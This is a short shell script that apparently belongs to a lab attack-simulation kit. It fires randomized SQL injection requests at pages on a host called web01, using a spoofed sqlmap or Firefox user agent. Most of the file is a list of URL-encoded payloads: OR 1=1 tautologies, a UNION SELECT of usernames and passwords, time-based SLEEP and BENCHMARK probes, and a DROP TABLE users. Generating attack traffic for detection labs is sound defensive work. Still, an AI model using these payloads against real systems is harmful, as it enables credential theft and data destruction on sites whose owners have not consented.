#!/bin/sh
# SQL injection against web01 (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
AGENT=$(pick 1 "sqlmap/1.8.2#stable (https://sqlmap.org)" "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/128.0")
n=$(by_level 2 "$(rand 4 7)" "$(rand 10 14)")
step "SQL injection against web01 ($n requests)"
for i in $(seq "$n"); do
    page=$(pick 1 products.php item.php login.php search.php user.php news.php)
    param=$(pick 1 id cat uid q page_id user)
    payload=$(pick 1 "1%27%20OR%20%271%27=%271" "1%20UNION%20SELECT%20username,password%20FROM%20users--" \
        "1%27%20AND%20SLEEP(5)--%20-" "1;%20DROP%20TABLE%20users--" "1%20UNION%20ALL%20SELECT%20NULL,table_name%20FROM%20information_schema.tables--" \
        "admin%27%20OR%201=1--" "1%27%20OR%20%27a%27=%27a" "1)%20AND%20BENCHMARK(5000000,MD5(1))--")
    hit "/$page?$param=$payload"
    nap
done
done_attack "sql injection finished"
